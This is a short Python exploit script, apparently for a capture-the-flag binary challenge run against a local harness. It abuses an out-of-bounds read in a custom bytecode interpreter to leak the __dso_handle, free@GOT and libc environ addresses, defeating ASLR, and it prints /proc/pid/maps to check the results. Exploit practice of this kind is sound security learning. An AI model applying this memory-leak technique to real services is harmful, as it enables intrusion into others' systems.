import sys, time
sys.path.insert(0, "/tmp/ob")
from obasm import Program, DSO_HANDLE, FREE_GOT, offset_for_pie_addr, offset_for_abs_addr
from harness import Local

FREE_OFF_LIBC = 0xa52d0
ENVIRON_OFF_LIBC = 0x222200

p = Program()
p.ldimm(1, 0xFFFFFFFFFFFFFFFF)
p.obj(0, 1)
off_dso = offset_for_pie_addr(DSO_HANDLE, 0)
p.ldimm(2, off_dso)
p.rd(5, 0, 2)
p.out(5)
off_free = offset_for_pie_addr(FREE_GOT, 0)
p.ldimm(2, off_free)
p.rd(6, 0, 2)
p.out(6)
p.inp(2)
p.rd(7, 0, 2)
p.out(7)
p.inp(3)   # keep it blocked so we can inspect /proc/pid/maps before it exits
p.halt()

h = Local()
try:
    h.send_program(p.buf)
    banner = h.banner()
    dso = h.out_u64()
    pie_base = dso - DSO_HANDLE
    free_leak = h.out_u64()
    libc_base = free_leak - FREE_OFF_LIBC
    environ_abs = libc_base + ENVIRON_OFF_LIBC
    off = offset_for_abs_addr(environ_abs, pie_base, 0)
    h.send_u64(off)
    stackptr = h.out_u64()
    print("computed pie_base:", hex(pie_base))
    print("computed libc_base:", hex(libc_base))
    print("leaked stack addr (envp[0] loc):", hex(stackptr))

    maps = open(f"/proc/{h.p.pid}/maps").read()
    print("---- /proc/pid/maps ----")
    print(maps)
finally:
    h.close()
